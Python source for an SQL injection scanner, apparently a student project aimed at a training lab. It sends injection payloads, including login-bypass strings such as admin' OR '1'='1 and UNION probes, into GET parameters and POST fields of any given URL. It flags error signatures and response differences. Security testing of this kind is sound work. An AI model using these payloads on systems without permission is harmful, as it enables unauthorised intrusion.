import sys
import re
import json
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import requests

SQL_ERRORS = [
    "sql syntax",
    "sqlite3",
    "jdbc",
    "hsqldb",
    "org.h2",
    "psql",
    "postgresql",
    "mysql",
    "ora-",
    "unclosed quotation mark",
    "quoted string not properly terminated",
    "syntax error",
    "sqlstate",
    "db2 sql error",
    "column count",
]

SQLI_PAYLOADS = [
    "'",
    '"',
    "')",
    "'))",
    "' OR '1'='1",
    "' OR 1=1 -- ",
    "' OR 1=1#",
    "\" OR \"1\"=\"1",
    "1 OR 1=1",
    "1' ORDER BY 1-- ",
    "1' UNION SELECT NULL-- ",
    "tom' -- ",
    "admin' OR '1'='1",
]

BOOL_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    ("' OR '1'='1", "' AND '1'='2"),
    ("1=1", "1=2"),
]

FALLBACK_FIELD_NAMES = [
    "username_login",
    "password_login",
    "username",
    "password",
    "userid",
    "userid_6a",
    "userid_sql_only_input_validation",
    "account",
    "accountName",
    "last_name",
    "name",
    "id",
    "query",
    "search",
    "email",
]


def mutate_url(target_url: str, param_name: str, payload: str, existing_params: dict) -> str:
    parsed = urlparse(target_url)
    updated = {k: list(v) for k, v in existing_params.items()}
    if updated:
        base_val = updated[param_name][0] if updated.get(param_name) else ""
        updated[param_name] = [base_val + payload]
    else:
        updated[param_name] = [payload]
    return urlunparse(parsed._replace(query=urlencode(updated, doseq=True)))


def find_sql_error(text: str) -> str | None:
    low = text.lower()
    for err in SQL_ERRORS:
        if err in low:
            return err
    return None


def apply_cookie_header(session: requests.Session, cookie_val: str) -> str:
    cleaned = (cookie_val or "").strip()
    if not cleaned:
        return ""
    if "JSESSIONID=" not in cleaned.upper() and "=" not in cleaned:
        cleaned = f"JSESSIONID={cleaned}"
    session.headers.update({"Cookie": cleaned})
    return cleaned


def extract_form_inputs(html_text: str) -> list[str]:
    names = []
    for match in re.finditer(r"<(?:input|textarea|select)\b[^>]*>", html_text, flags=re.IGNORECASE):
        tag = match.group(0)
        name_m = re.search(r'\bname\s*=\s*["\']([^"\']+)["\']', tag, flags=re.IGNORECASE)
        id_m = re.search(r'\bid\s*=\s*["\']([^"\']+)["\']', tag, flags=re.IGNORECASE)
        chosen = (name_m.group(1) if name_m else (id_m.group(1) if id_m else "")).strip()
        if chosen and chosen not in names:
            names.append(chosen)
    return names


def normalize_body(text: str) -> str:
    return re.sub(r"\s+", " ", (text or "").strip().lower())


def check_response(base_status: int, base_norm: str, resp_status: int, resp_text: str) -> str | None:
    err = find_sql_error(resp_text)
    if err:
        return f"SQL error signature: {err}"
    if base_status and resp_status != base_status:
        return f"HTTP status changed from {base_status} to {resp_status}"
    if resp_status == 500:
        return "HTTP 500 Internal Server Error"
    norm_resp = normalize_body(resp_text)
    if base_norm and norm_resp != base_norm and abs(len(norm_resp) - len(base_norm)) >= 8:
        return f"Response changed vs baseline ({len(norm_resp)} vs {len(base_norm)} chars)"
    return None


def scan(target_url: str, cookie_val: str = "") -> list[dict]:
    findings = []
    session = requests.Session()
    session.headers.update({
        "User-Agent": "FYP-Scanner-Pro/2.0",
        "Accept": "application/json, text/html, */*",
    })
    applied_cookie = apply_cookie_header(session, cookie_val)
    parsed = urlparse(target_url)

    base_get_status = 0
    base_get_norm = ""
    discovered_fields = []

    try:
        base_get = session.get(target_url, timeout=8)
        base_get_status = base_get.status_code
        base_get_norm = normalize_body(base_get.text)
        discovered_fields = extract_form_inputs(base_get.text)
    except requests.RequestException:
        pass

    # 1. GET query parameter testing (error, status, diff, and boolean true/false)
    query_params = parse_qs(parsed.query, keep_blank_values=True)
    get_param_names = list(query_params.keys()) if query_params else ["id", "name", "user", "account", "query"]

    for p_name in get_param_names[:8]:
        for payload in SQLI_PAYLOADS:
            test_url = mutate_url(target_url, p_name, payload, query_params)
            try:
                resp = session.get(test_url, timeout=8)
                reason = check_response(base_get_status, base_get_norm, resp.status_code, resp.text)
                if reason:
                    findings.append({
                        "type": "SQL Injection",
                        "parameter": f"{p_name} (GET)",
                        "payload": payload,
                        "url": test_url,
                        "severity": "High",
                        "evidence": reason,
                        "request_raw": (
                            f"GET {test_url} HTTP/1.1\n"
                            f"Host: {parsed.netloc}\n"
                            + (f"Cookie: {applied_cookie}\n" if applied_cookie else "")
                        ),
                    })
                    return findings
            except requests.RequestException:
                continue

        for t_pay, f_pay in BOOL_PAIRS:
            try:
                r_true = session.get(mutate_url(target_url, p_name, t_pay, query_params), timeout=8)
                r_false = session.get(mutate_url(target_url, p_name, f_pay, query_params), timeout=8)
                if normalize_body(r_true.text) != normalize_body(r_false.text) or r_true.status_code != r_false.status_code:
                    findings.append({
                        "type": "SQL Injection",
                        "parameter": f"{p_name} (GET boolean)",
                        "payload": f"{t_pay} vs {f_pay}",
                        "url": target_url,
                        "severity": "High",
                        "evidence": "Boolean true/false payloads produced different responses",
                        "request_raw": (
                            f"GET {mutate_url(target_url, p_name, t_pay, query_params)} HTTP/1.1\n"
                            f"Host: {parsed.netloc}\n"
                            + (f"Cookie: {applied_cookie}\n" if applied_cookie else "")
                        ),
                    })
                    return findings
            except requests.RequestException:
                continue

    # 2. Build candidate POST fields (HTML inputs + common names)
    candidate_fields = []
    for f in discovered_fields + FALLBACK_FIELD_NAMES:
        if f not in candidate_fields:
            candidate_fields.append(f)
    active_fields = candidate_fields[:16]

    benign_data = {f: "testuser" for f in active_fields}
    base_post_status = 0
    base_post_norm = ""
    try:
        base_post = session.post(target_url, data=benign_data, timeout=8)
        base_post_status = base_post.status_code
        base_post_norm = normalize_body(base_post.text)
    except requests.RequestException:
        pass

    # 3. Individual & paired POST field testing
    for f_name in active_fields:
        for payload in SQLI_PAYLOADS:
            req_data = {k: ("testuser" if k != f_name else payload) for k in active_fields}
            # If testing a username/user/email field, also populate a dummy password field
            if any(token in f_name.lower() for token in ("user", "login", "email", "name")):
                for pw_key in active_fields:
                    if "pass" in pw_key.lower():
                        req_data[pw_key] = "testpass"
            try:
                r = session.post(target_url, data=req_data, timeout=8)
                reason = check_response(base_post_status, base_post_norm, r.status_code, r.text)
                if reason:
                    findings.append({
                        "type": "SQL Injection",
                        "parameter": f"{f_name} (POST)",
                        "payload": payload,
                        "url": target_url,
                        "severity": "High",
                        "evidence": reason,
                        "request_raw": (
                            f"POST {target_url} HTTP/1.1\n"
                            f"Host: {parsed.netloc}\n"
                            f"Content-Type: application/x-www-form-urlencoded\n"
                            + (f"Cookie: {applied_cookie}\n" if applied_cookie else "")
                            + f"\n{urlencode(req_data)}"
                        ),
                    })
                    return findings
            except requests.RequestException:
                continue

        for t_pay, f_pay in BOOL_PAIRS:
            try:
                d_true = {k: ("testuser" if k != f_name else t_pay) for k in active_fields}
                d_false = {k: ("testuser" if k != f_name else f_pay) for k in active_fields}
                r_true = session.post(target_url, data=d_true, timeout=8)
                r_false = session.post(target_url, data=d_false, timeout=8)
                if normalize_body(r_true.text) != normalize_body(r_false.text) or r_true.status_code != r_false.status_code:
                    findings.append({
                        "type": "SQL Injection",
                        "parameter": f"{f_name} (POST boolean)",
                        "payload": f"{t_pay} vs {f_pay}",
                        "url": target_url,
                        "severity": "High",
                        "evidence": "Boolean true/false POST payloads produced different responses",
                        "request_raw": (
                            f"POST {target_url} HTTP/1.1\n"
                            f"Host: {parsed.netloc}\n"
                            f"Content-Type: application/x-www-form-urlencoded\n"
                            + (f"Cookie: {applied_cookie}\n" if applied_cookie else "")
                            + f"\n{urlencode(d_true)}"
                        ),
                    })
                    return findings
            except requests.RequestException:
                continue

    return findings


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("[]")
        sys.exit(0)
    cookie_arg = sys.argv[2] if len(sys.argv) > 2 else ""
    try:
        print(json.dumps(scan(sys.argv[1], cookie_arg)))
    except Exception as exc:
        print(json.dumps([{"_error": str(exc)}]))
